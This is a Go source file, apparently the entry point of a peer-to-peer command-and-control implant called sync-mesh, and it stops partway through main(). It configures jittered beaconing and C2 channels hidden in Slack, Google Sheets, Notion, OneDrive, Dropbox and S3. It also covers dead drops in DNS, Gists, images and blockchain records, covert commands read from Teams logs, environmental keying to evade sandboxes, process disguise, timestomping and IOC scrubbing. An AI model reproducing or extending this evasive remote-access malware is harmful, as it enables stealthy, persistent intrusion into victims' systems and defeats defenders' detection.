package main

import (
	"context"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"net"
	"os"
	"os/signal"
	"sort"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	"encoding/base64"

	"github.com/libp2p/go-libp2p/core/peer"

	"internal/sync-mesh/pkg/buildtag"
	"internal/sync-mesh/pkg/canary"
	"internal/sync-mesh/pkg/clipboard"
	"internal/sync-mesh/pkg/command"
	"internal/sync-mesh/pkg/discovery"
	"internal/sync-mesh/pkg/engsync"
	"internal/sync-mesh/pkg/evasion"
	"internal/sync-mesh/pkg/ipc"
	"internal/sync-mesh/pkg/logger"
	"internal/sync-mesh/pkg/lots"
	"internal/sync-mesh/pkg/node"
	"internal/sync-mesh/pkg/opchat"
	"internal/sync-mesh/pkg/polling"
	"internal/sync-mesh/pkg/protocol"
	"internal/sync-mesh/pkg/resolver"
	"internal/sync-mesh/pkg/rlysig"
	"internal/sync-mesh/pkg/safego"
	"internal/sync-mesh/pkg/screen"
	"internal/sync-mesh/pkg/signing"
	"internal/sync-mesh/pkg/socks"
	"internal/sync-mesh/pkg/stealth"
	"internal/sync-mesh/pkg/teamsc2"
	"internal/sync-mesh/pkg/via"
)

func envOrDefault(key, fallback string) string {
	if v := os.Getenv(key); v != "" {
		return v
	}
	return fallback
}

// splitCSV splits a comma-separated flag value into trimmed, non-empty items.
func splitCSV(s string) []string {
	var out []string
	for _, part := range strings.Split(s, ",") {
		if p := strings.TrimSpace(part); p != "" {
			out = append(out, p)
		}
	}
	return out
}

// forceRelayStatics returns the bootstrap peers as static relay candidates when
// --force-relay is set: the peer we bootstrap through is, by construction, the
// one that bridges us to the wider mesh, so it is the relay we reserve on. Empty
// otherwise (AutoRelay then falls back to mesh discovery).
func forceRelayStatics(force bool, bootstrap string) []string {
	if !force {
		return nil
	}
	return splitCSV(bootstrap)
}

// errHourWindowUnset distinguishes "not configured" from "configured wrongly".
// The caller must stay quiet about the first and must NOT stay quiet about the
// second; collapsing both into one bool is what made a typo invisible.
var errHourWindowUnset = errors.New("not set")

// parseHourWindow parses a "START-END" hour window (24h, 0..23) as used by
// -work-hours / -sleep-hours.
//
// IT RETURNS A REASON, and it is strict. The previous version returned a bare
// ok=false and was wrong in both directions: `9:00-17:00`, `9 - 17` and `9—17`
// (an em-dash, which is what a copy-paste from a ticket produces) were REJECTED
// SILENTLY, while `9-17x` and `9-17-20` were ACCEPTED with the trailing garbage
// ignored. Since the caller disables a window it cannot parse, a plausible typo
// meant the rascal beaconed around the clock while the operator believed it was
// confined to working hours — and nothing said so.
//
// Lenient parsing is not a kindness here. Accepting `9:00-17:00` by taking the
// hour would be the same silent guess in a nicer coat, so it is refused and the
// expected form is named instead.
func parseHourWindow(s string) (start, end int, err error) {
	s = strings.TrimSpace(s)
	if s == "" {
		return 0, 0, errHourWindowUnset
	}
	a, b, found := strings.Cut(s, "-")
	if !found {
		return 0, 0, fmt.Errorf("want START-END (24h, e.g. 9-17), got %q", s)
	}
	a, b = strings.TrimSpace(a), strings.TrimSpace(b)
	start, err = strconv.Atoi(a)
	if err != nil {
		return 0, 0, fmt.Errorf("start %q is not a plain hour (want 0..23)", a)
	}
	end, err = strconv.Atoi(b)
	if err != nil {
		return 0, 0, fmt.Errorf("end %q is not a plain hour (want 0..23)", b)
	}
	if start < 0 || start > 23 || end < 0 || end > 23 {
		return 0, 0, fmt.Errorf("hours out of range: %d-%d (want 0..23)", start, end)
	}
	if start == end {
		return 0, 0, fmt.Errorf("zero-width window %d-%d", start, end)
	}
	return start, end, nil
}

// applyHourWindows builds the activity schedule and RETURNS THE WARNINGS rather
// than swallowing them.
//
// Extracted from main() so it can be tested at all: the fault it exists to
// prevent — a window silently disabled by a typo — lived in an inline else
// branch that no test could reach.
//
// A malformed window disables that window rather than refusing to start. For an
// implant that is the lesser evil: a build that will not run loses the host,
// whereas a wrong schedule is recoverable once somebody is told. Being told is
// the part that was missing.
func applyHourWindows(workHours, sleepHours string) (polling.HumanSchedule, []string) {
	sched := polling.DefaultHumanSchedule()
	var warns []string

	apply := func(flagName, raw string, set func(s, e int)) {
		s, e, err := parseHourWindow(raw)
		switch {
		case err == nil:
			set(s, e)
		case errors.Is(err, errHourWindowUnset):
			set(0, 0) // not configured: no warning, nothing was asked for
		default:
			set(0, 0)
			warns = append(warns, fmt.Sprintf("%s %q: %v — that window is DISABLED, "+
				"so beaconing is NOT confined to it", flagName, raw, err))
		}
	}
	apply("-work-hours", workHours, func(s, e int) { sched.WorkStart, sched.WorkEnd = s, e })
	apply("-sleep-hours", sleepHours, func(s, e int) { sched.SleepStart, sched.SleepEnd = s, e })
	return sched, warns
}

// formatBeaconTiming renders a live polling cadence for the `retime` reply. When
// unchanged is true it is a pure read-out (bare `retime`); otherwise it confirms
// the newly-applied cadence.
func formatBeaconTiming(t polling.TimingConfig, unchanged bool) string {
	win := func(start, end int) string {
		if start == end {
			return "off"
		}
		return fmt.Sprintf("%d-%d", start, end)
	}
	burst := "off"
	if t.Burst {
		burst = "on"
	}
	lead := "beacon cadence set:"
	if unchanged {
		lead = "beacon cadence (unchanged):"
	}
	return fmt.Sprintf(
		"%s poll %v-%v ±%d%% · log-normal σ=%g cap=%g× · burst=%s · work %s sleep %s",
		lead, t.MinInterval, t.MaxInterval, t.JitterPct, t.JitterSigma, t.JitterMaxMul,
		burst, win(t.Schedule.WorkStart, t.Schedule.WorkEnd), win(t.Schedule.SleepStart, t.Schedule.SleepEnd),
	)
}

// formatBeaconIdentity renders the live HTTP identity (User-Agent, uTLS hello
// family, extra header count) for the `reident` mesh-push summary. Header VALUES
// are deliberately NOT echoed — a header can carry an auth token, and a returned
// (later logged / exfiltrated) transcript must not surface it; only the names
// are listed so the operator can confirm the set without leaking secrets.
func formatBeaconIdentity(userAgent, tlsHello string, headers map[string]string, unchanged bool) string {
	hello := tlsHello
	if hello == "" {
		hello = "chrome (default)"
	}
	ua := userAgent
	if ua == "" {
		ua = "(transport default)"
	}
	names := "none"
	if len(headers) > 0 {
		keys := make([]string, 0, len(headers))
		for k := range headers {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		names = fmt.Sprintf("%d [%s]", len(keys), strings.Join(keys, ", "))
	}
	lead := "beacon identity set:"
	if unchanged {
		lead = "beacon identity (unchanged):"
	}
	return fmt.Sprintf("%s UA=%q · tls-hello=%s · headers=%s", lead, ua, hello, names)
}

// moduleIOCScrubber removes the internal Go module import path from strings.
// With -trimpath the module path is what remains of compiled-in file paths in
// runtime errors (e.g. "internal/sync-mesh/pkg/protocol/foo.go:12: ..."), and
// it is the greppable build-tree fingerprint flagged by the container audit
// (O-4). Stripping it collapses those to a generic "pkg/..." form.
var moduleIOCScrubber = strings.NewReplacer(
	"internal/sync-mesh/", "",
	"internal/sync-mesh", "",
)

// redactErr formats a command/handler error for return to the operator with the
// internal module import path stripped, so a returned — or later logged /
// exfiltrated — result transcript can't be grepped for the build tree's module
// identity (container-audit O-4). The operator channel is already E2E-encrypted;
// this is defence-in-depth. It deliberately touches ONLY the module IOC, leaving
// multiaddrs, IPs, and operator-supplied paths intact.
func redactErr(err error) string {
	if err == nil {
		return "error: unknown"
	}
	return "error: " + moduleIOCScrubber.Replace(err.Error())
}

// buildLoTSBackend constructs the single configured Living-off-Trusted-Sites
// backend (blueprint Module E), or nil if none is set. Precedence when several
// flags are given: Slack, Sheets, Notion, then Microsoft Graph.
//
// SECURITY: the SaaS C2 token/credential is read from $LOTS_TOKEN, never
// from a command-line flag (argv is visible in `ps` / /proc/<pid>/cmdline /
// EDR telemetry). Flags carry only the non-secret RESOURCE identifier.
func buildLoTSBackend() lots.Backend {
	needsToken := *lotsSlack != "" || *lotsSheets != "" || *lotsNotion != "" || *lotsGraph ||
		*lotsDropbox != "" || *lotsS3 != ""
	tok := os.Getenv("LOTS_TOKEN")
	if needsToken && tok == "" {
		logger.Warn("LoTS backend requested but $LOTS_TOKEN is empty — set the token in the environment (never on argv); LoTS disabled")
		return nil
	}
	switch {
	case *lotsSlack != "":
		return lots.NewSlackBackend(tok, *lotsSlack)
	case *lotsSheets != "":
		return lots.NewSheetsBackend(tok, *lotsSheets)
	case *lotsNotion != "":
		return lots.NewNotionBackend(tok, *lotsNotion)
	case *lotsGraph:
		return lots.NewMSGraphBackend(tok)
	case *lotsDropbox != "":
		b := lots.NewDropboxBackend(tok)
		if *lotsDropbox != "-" {
			b.Folder = *lotsDropbox
		}
		return b
	case *lotsS3 != "":
		be, err := buildS3Backend(tok, *lotsS3)
		if err != nil {
			logger.Warn("LoTS S3 backend misconfigured: %v; LoTS disabled", err)
			return nil
		}
		return be
	}
	return nil
}

// buildS3Backend parses the S3 resource ("region/bucket[/prefix]") and the
// $LOTS_TOKEN credential ("ACCESS_KEY:SECRET_KEY"). Both S3 secrets stay in the
// environment (never on argv). An empty prefix defaults to "rd/".
func buildS3Backend(token, resource string) (lots.Backend, error) {
	access, secret, ok := strings.Cut(token, ":")
	if !ok || access == "" || secret == "" {
		return nil, fmt.Errorf("$LOTS_TOKEN must be ACCESS_KEY:SECRET_KEY for s3")
	}
	region, rest, _ := strings.Cut(resource, "/")
	bucket, prefix, _ := strings.Cut(rest, "/")
	if region == "" || bucket == "" {
		return nil, fmt.Errorf("--lots-s3 must be region/bucket[/prefix]")
	}
	b := lots.NewS3Backend(access, secret, region, bucket)
	if prefix != "" {
		b.Prefix = strings.TrimSuffix(prefix, "/") + "/"
	}
	return b, nil
}

var (
	debug          = flag.Bool("debug", false, "Enable debug logging")
	listenPort     = flag.Int("port", 0, "Fixed listen port (0 = random)")
	bootstrap      = flag.String("bootstrap", "", "Comma-separated bootstrap peer multiaddrs")
	enableRelay    = flag.Bool("relay", false, "Enable circuit relay for NAT traversal")
	autoRelay      = flag.Bool("auto-relay", false, "Reserve a circuit on a relay-capable mesh peer when AutoNAT reports this node is unreachable")
	forceRelay     = flag.Bool("force-relay", false, "Skip AutoNAT and assume the configured relay role: with --auto-relay, assume private and always reserve a circuit on the bootstrap relay; with --relay alone, assume public so the hop service starts (serve reservations). Use on pnet/isolated segments where AutoNAT cannot converge")
	disc           = flag.String("discovery", "mdns", "Discovery mode: mdns, dht, both")
	wsPort         = flag.Int("ws-port", 443, "WebSocket listen port (default 443)")
	rendezvous     = flag.String("rendezvous", "", "DHT rendezvous key (default: own peer ID)")
	mdnsTag        = flag.String("mdns-tag", "", "mDNS service tag (default: _services._dns-sd)")
	psk            = flag.String("psk", envOrDefault("MESH_PSK", ""), "Pre-shared key for private network isolation (or $MESH_PSK)")
	dhtBootstrap   = flag.String("dht-bootstrap", "", "Comma-separated DHT bootstrap peer multiaddrs")
	dohEndpoint    = flag.String("doh", "https://cloudflare-dns.com/dns-query", "DNS-over-HTTPS endpoint (empty to disable)")
	coverDNS       = flag.Bool("cover-dns", false, "Emit throwaway decoy DNS lookups (common domains, jittered) through the DoH channel so a repeated DoH-TXT dead-drop query does not stand alone on the wire (blueprint 3.3; requires --doh). Raises query diversity, not undetectability.")
	tlsMimic       = flag.String("tls-mimic", "", "TLS SNI for fingerprint mimicry — set to a host that actually resolves to/fronts your C2 (e.g. a CDN edge). Empty disables. The old hardcoded 'www.google.com' default put a Google SNI on arbitrary C2 IPs, a classic SNI/IP-reputation mismatch shared across deployments (blueprint M8).")
	identityPath   = flag.String("identity", "", "Path to persist node identity across restarts (empty = ephemeral)")
	pollURL        = flag.String("poll-url", "", "HTTPS polling fallback URL (empty to disable)")
	pollMin        = flag.Duration("poll-min", 5*time.Second, "Minimum polling interval")
	pollMax        = flag.Duration("poll-max", 30*time.Second, "Maximum polling interval")
	pollJitter     = flag.Int("poll-jitter", 0, "Extra +/- percent randomness applied on top of the poll-min/poll-max fence (0-100, 0 = hard fence)")
	jitterSigma    = flag.Float64("jitter-sigma", 0.6, "Log-normal sigma for human-like inter-poll timing (spread/tail width). Lower ~0.3 = tighter/faster, higher ~0.9 = broader/stealthier. Range 0..3")
	jitterMax      = flag.Float64("jitter-max", 15, "Hard cap on the human-jitter multiplier so a tail draw can't blow out the delay (x base). Range 1..100")
	jitterBurst    = flag.Bool("jitter-burst", false, "Occasionally fire a burst of 3-8 rapid polls (200ms-3s) modelling a human clicking through tabs; these run below the poll-min floor by design")
	workHours      = flag.String("work-hours", "8-20", "Local office-hours window START-END (24h): beacon runs at the drawn rate inside it. START==END disables. e.g. 8-20")
	sleepHours     = flag.String("sleep-hours", "22-6", "Local sleep window START-END (24h): beacon cadence is slowed (x2) inside it; may wrap midnight. START==END disables. e.g. 22-6")
	pollEndpoints  = flag.String("poll-endpoints", "", "Comma-separated request paths to rotate across (empty = single --poll-url path)")
	pollLong       = flag.Duration("poll-long", 0, "Long-poll wait: server holds empty polls up to this (0 = disabled)")
	profilePath    = flag.String("profile", "", "Path to a malleable-C2 YAML profile (ADV-6): shapes the beacon's HTTP identity (user_agent, tls_hello, headers) and timing. Its network knobs are DEFAULTS — any flag passed explicitly on the command line overrides them.")
	maxLifetime    = flag.Duration("max-lifetime", 0, "Self-destruct after this duration (0 = disabled)")
	maxSilence     = flag.Duration("max-silence", 0, "Self-destruct after no mesh contact for this duration (0 = disabled)")
	stealthLog     = flag.Bool("stealth-logging", false, "Discard all log output")
	gatekeeper     = flag.Bool("gatekeeper", false, "Enable active-probing resistance (requires --psk and --tls-mimic)")
	coverSite      = flag.String("cover-site", "static", "Gatekeeper cover site: 'static' for built-in page, or URL to reverse-proxy")
	obfs           = flag.Bool("obfs", false, "Enable AES-CTR wire obfuscation (requires --psk and --tls-mimic)")
	forwardSecrecy = flag.Bool("fs", false, "Per-direct-stream forward secrecy: run a fresh ephemeral X25519 handshake on every direct C2 stream so a later PSK compromise cannot decrypt previously captured direct-stream payloads (requires --psk; all mesh peers must enable it — see docs)")
	requireSigned  = flag.Bool("require-signed-bofs", false, "Refuse to execute/cache BOFs that are not signed by the baked operator key (Module S.6)")

	deadDropHTTP   = flag.String("deaddrop-http", "", "Comma-separated HTTPS dead-drop URLs for resilient bootstrap")
	deadDropDoHTXT = flag.String("deaddrop-doh-txt", "", "Comma-separated domains carrying dead-drops in DNS TXT records")
	deadDropStatic = flag.String("deaddrop-static", "", "Comma-separated base64 sealed dead-drop blobs (offline fallback)")
	deadDropGist   = flag.String("deaddrop-gist", "", "Comma-separated raw Gist/snippet URLs carrying dead-drops")
	deadDropLoTS   = flag.String("deaddrop-lots", "", "Comma-separated trusted-site URLs embedding a PSK-marked dead-drop")
	deadDropChain  = flag.String("deaddrop-chain", "", "Comma-separated chain-explorer URLs carrying a dead-drop in an OP_RETURN")
	deadDropImage  = flag.String("deaddrop-image", "", "Comma-separated image URLs carrying a dead-drop in the pixel structure (survives hosts that RE-RENDER the file, e.g. avatar CDNs — see deaddrop-encode --image)")

	// Living-off-Trusted-Sites C2 fallback (blueprint Module E). At most one
	// backend is used. Flags carry only the non-secret RESOURCE id; the token
	// comes from $LOTS_TOKEN (never argv).
	lotsSlack   = flag.String("lots-slack", "", "LoTS Slack C2 fallback: CHANNEL_ID (bot token via $LOTS_TOKEN)")
	lotsSheets  = flag.String("lots-sheets", "", "LoTS Google Sheets C2 fallback: SPREADSHEET_ID (OAuth token via $LOTS_TOKEN)")
	lotsNotion  = flag.String("lots-notion", "", "LoTS Notion C2 fallback: BLOCK_ID (integration token via $LOTS_TOKEN)")
	lotsGraph   = flag.Bool("lots-msgraph", false, "LoTS Microsoft Graph C2 fallback (OneDrive app folder; OAuth token via $LOTS_TOKEN)")
	lotsDropbox = flag.String("lots-dropbox", "", "LoTS Dropbox C2 fallback: FOLDER (default /rd; OAuth token via $LOTS_TOKEN)")
	lotsS3      = flag.String("lots-s3", "", "LoTS S3 C2 fallback: region/bucket[/prefix] (creds via $LOTS_TOKEN as ACCESS_KEY:SECRET_KEY)")
	lotsMin     = flag.Duration("lots-min", 30*time.Second, "Minimum LoTS beacon interval")
	lotsMax     = flag.Duration("lots-max", 5*time.Minute, "Maximum LoTS beacon interval")

	// teamsPoll enables the Teams-log covert command channel (pkg/teamsc2): the
	// rascal tail-follows Teams' LOCAL message-log file for AES-256-GCM-sealed
	// commands the operator injected via a Teams chat message. Receive side has
	// ZERO inbound network traffic; results still return over the mesh. 0 disables.
	teamsPoll = flag.Duration("teams-poll", parseDurOr(teamsPollDefault, 0), "Poll Teams' local message log for covert commands at this interval (0 = disabled). Windows/macOS/Linux (self-disables where Teams is absent); results return over the mesh, never Teams.")

	// opName is this operator's display handle in the multi-operator chat/presence
	// roster (pkg/opchat). Empty falls back to a short node id. Only meaningful on
	// an operator node (one that signs in); rascals just relay the topic.
	opName = flag.String("op-name", "", "Operator display name for the multi-operator chat + presence roster (default: short node id)")
)

// tf is the transport flag set (-transport and the -ovl-* flags). It is built
// in transport_flags.go so the baked defaults below can be tested without the
// global flag set.
//
// withChannels hands it the two non-transport flags that decide whether a
// signaling channel exists at all, so that `-rly-signal poll` with no
// -poll-url is refused at parse time rather than after a relay allocation has
// been taken for it. The pointers are the flags themselves, because the
// profile fills both of them before the transport is resolved; rlyChannels
// says the rest.
var tf = defineTransportFlags(flag.CommandLine, bakedTransport{
	mode:   transportDefault,
	peers:  yggPeersDefault,
	listen: yggListenDefault,
	allow:  yggAllowDefault,

	rlyHost:     rlyHostDefault,
	rlyLifetime: rlyLifetimeDefault,
	rlyIdle:     rlyIdleDefault,
	rlySignal:   rlySignalDefault,
	rlyAnytime:  rlyAnytimeDefault,
}).withChannels(rlyChannels{pollURL: pollURL, logPoll: teamsPoll})

// transportDefault, yggPeersDefault, yggListenDefault and yggAllowDefault are
// baked by kitgen (-X main.<name>=<value>) so a generated rascal picks its
// transport with no on-target flag. Empty = the flag's own default; an explicit
// flag always wins. A target kit gets its peering from a PSK-sealed dead drop,
// so yggPeersDefault is for lab and hub kits only.
var (
	transportDefault string
	yggPeersDefault  string
	yggListenDefault string
	yggAllowDefault  string
)

// The five relay-transport stamps, in the shape of the four above: kitgen
// writes them with -X main.<name>=<value> so a generated rascal picks its
// relay posture with no on-target flag, an empty field means "the flag's own
// default", and an explicit flag always wins.
//
// ALL FIVE ARE STRINGS, including the duration and the boolean, because that
// is all a -X stamp can write. Each is parsed through the flag it belongs to,
// so a bad stamp is refused with that flag's name in the message rather than
// silently becoming the default — see rlyBakedOr and checkBake in
// transport_flags.go for why that differs from teamsPollDefault's treatment.
//
// rlyHostDefault is EMPTY in every shipped kit unless an operator overrides
// the front end, and that is the point: a hostname here would be a
// string-table literal in the untagged build too, where the rest of the relay
// API strings are behind the build tag.
var (
	rlyHostDefault     string
	rlyLifetimeDefault string
	rlyIdleDefault     string
	rlySignalDefault   string
	rlyAnytimeDefault  string
)

// teamsPollDefault is baked by kitgen (-X main.teamsPollDefault=<dur>) so a
// generated rascal enables the Teams channel with no on-target flag. Empty =
// disabled unless --teams-poll is passed.
var teamsPollDefault string

// profileDefaultB64 is a base64-encoded malleable-C2 YAML profile baked by
// kitgen (-X main.profileDefaultB64=<b64>) so a generated rascal shapes its
// HTTP identity / timing / disguise / keying with no on-target -profile flag.
// An explicit -profile always wins over this baked default. Empty = none.
var profileDefaultB64 string

// parseDurOr parses a duration string, returning def on empty/invalid input so a
// bad baked value can never stop the rascal from starting.
func parseDurOr(s string, def time.Duration) time.Duration {
	if s == "" {
		return def
	}
	d, err := time.ParseDuration(s)
	if err != nil {
		return def
	}
	return d
}

// RadarResult holds discovered node info
type RadarResult struct {
	PeerID    string `json:"peer_id"`
	Latency   int64  `json:"latency_ms"`
	Timestamp int64  `json:"timestamp"`
}

var (
	radarMu      sync.Mutex
	radarResults = make(map[string]RadarResult)
	radarActive  = false
	radarStart   time.Time
)

// opChat is the node's multi-operator chat + presence channel (pkg/opchat), set
// up during startup and consulted by the chat-* IPC commands. nil until wired
// (or if setup fails); the handlers guard for that.
var opChat *opchat.OpChat

// interceptRelay is the operator-side half of the on-target TLS intercept plane
// (pkg/command): it accepts a target's capture stream and bridges it to the local
// controller over IPC, and the intercept-rules IPC verb writes tamper rules back
// down onto that open stream. nil until wired / if the IPC server is absent.
var interceptRelay *command.InterceptRelay

// logtapRelay is the operator-side half of the host-telemetry (ETW/Unified-
// Logging/journald) streaming plane (pkg/command): it accepts a target's log
// stream and pushes the opaque NDJSON envelopes up to the local controller's Log
// Explorer over IPC. One-way (no downward channel). nil until wired / if the IPC
// server is absent.
var logtapRelay *command.LogtapRelay

// engSync is the node's engagement-head sync plane (pkg/engsync): a direct,
// PSK-derived operator-to-operator stream that keeps the active engagement's
// identity (name/scope/status/owner/version) from diverging between controllers,
// without broadcasting over non-owned rascals. nil until wired / if setup fails;
// the eng-* IPC handlers guard for that.
var engSync *engsync.Syncer

// Topology graph data
type TopoGraph struct {
	Nodes    []TopoNode    `json:"nodes"`
	Edges    []TopoEdge    `json:"edges"`
	Clusters []TopoCluster `json:"clusters,omitempty"`
}
type TopoNode struct {
	ID           string `json:"id"`
	CIDRRange    string `json:"cidr_range,omitempty"`
	IP           string `json:"ip,omitempty"`
	HasInternet  bool   `json:"has_internet,omitempty"`
	IsController bool   `json:"is_controller,omitempty"`
	IsSelf       bool   `json:"is_self,omitempty"`
	Color        string `json:"color,omitempty"`
	// Overlay marks a peer reached over the overlay transport rather than
	// over IP. Such a peer has no address extractIPFromMultiaddr can read —
	// the overlay component carries a KEY, not an IP — so without this flag
	// it would be indistinguishable from a peer whose address we simply
	// failed to parse, and the console would draw it as a plain rascal.
	Overlay bool `json:"overlay,omitempty"`
}
type TopoEdge struct {
	Source string `json:"source"`
	Target string `json:"target"`
}

// topoClassify reduces a peer's connection addresses to how THIS node reaches
// it: the peer's IP if there is one, and whether the overlay is the only way
// there.
//
// OVERLAY MEANS "REACHED ONLY OVER THE OVERLAY", which is a decision and not a
// detail. A bridge (-transport ovl+tcp) holds both kinds of address at once and
// comes out as a plain rascal, because an IP path to it exists and that is how
// this console reaches it. The flag answers the question an operator actually
// has — "is there a route to this peer that does not go through the overlay?" —
// and a bridge's answer is yes.
//
// Every address is scanned. The first version broke out of the loop on the
// first address that yielded an IP, so whether a bridge came out as overlay
// depended on the ORDER host.Addrs() happened to return — which made the
// console's drawing a matter of luck.
func topoClassify(addrs []string) (ip string, overlay bool) {
	sawOverlay := false
	for _, addr := range addrs {
		if node.IsOverlayAddr(addr) {
			sawOverlay = true
			continue
		}
		if ip != "" {
			continue // the first IP wins; the rest are the same host
		}
		if got := extractIPFromMultiaddr(addr); got != "" {
			ip = got
		}
	}
	return ip, sawOverlay && ip == ""
}

// topoOverlayGroup is the cluster key for peers that have no IP at all. It is
// not a CIDR and must not look like one: the console groups by this string and
// prints it as the hull's label, so it has to read as what it is.
const topoOverlayGroup = "overlay"

type TopoCluster struct {
	Name      string `json:"name"`
	CIDRRange string `json:"cidr_range"`
	Color     string `json:"color"`
}

var (
	topoMu     sync.Mutex
	topoGraph  = make(map[string][]string) // nodeID -> list of peers
	topoActive = false
)

// extractIPFromMultiaddr extracts the first IPv4 address from a libp2p multiaddr
func extractIPFromMultiaddr(addr string) string {
	// Parse multiaddr format: /ip4/127.0.0.1/tcp/12345
	parts := strings.Split(addr, "/")
	for i := 0; i < len(parts)-1; i++ {
		if (parts[i] == "ip4" || parts[i] == "ip6") && i+1 < len(parts) {
			return parts[i+1]
		}
	}
	return ""
}

// calculateCIDRRange calculates a /24 CIDR range for a given IP address
// e.g., 192.168.1.100 -> 192.168.1.0/24
func calculateCIDRRange(ipStr string) string {
	if ipStr == "" {
		return ""
	}
	ip := net.ParseIP(ipStr)
	if ip == nil {
		return ""
	}

	// For IPv4, create /24 network
	if ip.To4() != nil {
		// Zero out the last octet
		ip = ip.Mask(net.CIDRMask(24, 32))
		return ip.String() + "/24"
	}

	// For IPv6, create /64 network
	ip = ip.Mask(net.CIDRMask(64, 128))
	return ip.String() + "/64"
}

// hasInternetAccessFromIP reports whether an IP is globally reachable.
func hasInternetAccessFromIP(ipStr string) bool {
	ip := net.ParseIP(ipStr)
	if ip == nil {
		return false
	}

	return !ip.IsLoopback() &&
		!ip.IsPrivate() &&
		!ip.IsLinkLocalUnicast() &&
		!ip.IsLinkLocalMulticast() &&
		!ip.IsUnspecified()
}

// parseCIDRRange parses CIDR notation and returns the network and prefix
// e.g., "192.168.1.0/24" -> ParseCIDR result
func parseCIDRRange(cidrStr string) (*net.IPNet, error) {
	_, ipNet, err := net.ParseCIDR(cidrStr)
	return ipNet, err
}

// groupNodesByCIDR categorizes nodes and creates clusters based on CIDR ranges
func groupNodesByCIDR(nodes []TopoNode) []TopoCluster {
	cidrGroups := make(map[string][]string)
	cidrToColor := make(map[string]string)
	validCIDRs := make(map[string]bool)

	// Group nodes by CIDR range
	for _, node := range nodes {
		if node.CIDRRange != "" {
			// Verify it's a valid CIDR
			if _, err := parseCIDRRange(node.CIDRRange); err == nil {
				cidrGroups[node.CIDRRange] = append(cidrGroups[node.CIDRRange], node.ID)
				validCIDRs[node.CIDRRange] = true
			}
		}
	}

	// Assign colors to CIDR ranges
	colors := []string{
		"#3D9DFF", "#00D8FF", "#5AC8FA", "#00FF88", "#88FF00",
		"#FFCC00", "#FFB700", "#FF8C42", "#FF6B9D", "#C74E9E",
	}
	colorIdx := 0
	for cidr := range validCIDRs {
		cidrToColor[cidr] = colors[colorIdx%len(colors)]
		colorIdx++
	}

	// Create clusters
	clusters := []TopoCluster{}
	for cidr, nodeIDs := range cidrGroups {
		if len(nodeIDs) > 0 { // Only create cluster if there are nodes
			clusters = append(clusters, TopoCluster{
				Name:      cidr,
				CIDRRange: cidr,
				Color:     cidrToColor[cidr],
			})
		}
	}

	return clusters
}

func main() {
	flag.Parse()
	if *debug {
		logger.SetLevel(logger.LevelDebug)
	}

	if *stealthLog {
		logger.Discard()
	}

	// The flags given on the command line, which a profile must not override.
	set := map[string]bool{}
	flag.Visit(func(f *flag.Flag) { set[f.Name] = true })

	// Check the transport in two phases. This first one runs before the profile
	// is read, so a mistyped -transport is fatal before anything else (profile
	// load, DoH, cover DNS, listeners) has side effects; tf.resolve below
	// finishes the job once the profile has had its say.
	if err := tf.early(set); err != nil {
		logger.Fatal("%v", err)
	}

	// Malleable-C2 profile (ADV-6): load the YAML profile, then let it fill any
	// network knob the operator did NOT set explicitly on the command line. The
	// HTTP-identity knobs (user_agent, tls_hello, headers) have no standalone flag
	// and are threaded into the polling client below via profileNet.
	var profileNet evasion.NetworkConfig
	var profileScrubBuffers bool
	// Profile source: an explicit -profile file wins; otherwise a kitgen-baked
	// profile (main.profileDefaultB64) is used when present, so a generated
	// rascal carries its malleable-C2 shape with no on-target flag.
	var profileRaw []byte
	if *profilePath != "" {
		raw, err := os.ReadFile(*profilePath)
		if err != nil {
			logger.Fatal("--profile: read %s: %v", *profilePath, err)
		}
		profileRaw = raw
	} else if profileDefaultB64 != "" {
		raw, err := base64.StdEncoding.DecodeString(profileDefaultB64)
		if err != nil {
			logger.Fatal("baked profile: invalid base64: %v", err)
		}
		profileRaw = raw
	}
	if profileRaw != nil {
		prof, err := evasion.DecodeProfileYAML(profileRaw)
		if err != nil {
			logger.Fatal("profile: %v", err)
		}
		profileNet = prof.Network
		profileScrubBuffers = prof.Runtime.ScrubTransientBuffers
		for _, f := range profileNet.Lint() {
			if f.Severity == evasion.LintError || f.Severity == evasion.LintWarn {
				logger.Warn("profile lint [%s] %s: %s", f.Severity, f.Field, f.Message)
			}
		}

		// Environmental keying (ADV-6): if the profile constrains WHERE this
		// implant may run, evaluate the guard BEFORE any network activity or
		// process work and exit quietly on a mismatch — the classic "detonate
		// only on the intended target" control. A quiet os.Exit(0) leaks nothing
		// to a sandbox/analyst about why it declined to run; the reason is only
		// visible under -debug. Checks the current platform cannot perform are
		// recorded as "skipped:" (not failures) inside Evaluate().
		if kr := prof.Keying.Evaluate(); !kr.OK {
			logger.Debug("environmental keying gate not satisfied (%s); checked=%v", kr.Reason, kr.Checked)
			os.Exit(0)
		}

		// Process disguise (ADV-6): apply process-name / argv-scrub / timestomp
		// masking from the profile. Apply() never aborts — it reports what it
		// could and could not do (unsupported steps land in Skipped, not faked),
		// so the honesty contract holds. This is what closes container-audit
		// findings O-2/O-3/O-7 when a profile is supplied.
		if ar := prof.Disguise.Apply(); len(ar.Applied) > 0 || len(ar.Skipped) > 0 {
			if len(ar.Applied) > 0 {
				logger.Debug("disguise applied: %s", strings.Join(ar.Applied, ", "))
			}
			for _, s := range ar.Skipped {
				logger.Debug("disguise skipped: %s", s)
			}
		}

		// Launch mitigations. Only the in-process half can be applied here —
		// ghosting/ppid/sideload are decisions made by whatever CREATED this
		// process, and Apply() says so instead of reporting them as done.
		//
		// IT RUNS AFTER THE DISGUISE, DELIBERATELY. block_non_ms_signed_dlls is
		// irreversible and refuses every later non-Microsoft image load, so
		// anything that needs to load a library has to have done so first.
		if ar := prof.Launch.Apply(); len(ar.Applied) > 0 || len(ar.Skipped) > 0 {
			if len(ar.Applied) > 0 {
				logger.Debug("launch applied: %s", strings.Join(ar.Applied, ", "))
			}
			for _, s := range ar.Skipped {
				logger.Debug("launch skipped: %s", s)
			}
		}

		if !set["poll-url"] && profileNet.PollURL != "" {
			*pollURL = profileNet.PollURL
		}
		if !set["poll-min"] && profileNet.PollMinMs > 0 {
			*pollMin = time.Duration(profileNet.PollMinMs) * time.Millisecond
		}
		if !set["poll-max"] && profileNet.PollMaxMs > 0 {
			*pollMax = time.Duration(profileNet.PollMaxMs) * time.Millisecond
		}
		if !set["poll-jitter"] && profileNet.PollJitterPct > 0 {
			*pollJitter = profileNet.PollJitterPct
		}
		if !set["jitter-sigma"] && profileNet.JitterSigma > 0 {
			*jitterSigma = profileNet.JitterSigma
		}
		if !set["jitter-max"] && profileNet.JitterMaxMul > 0 {
			*jitterMax = profileNet.JitterMaxMul
		}
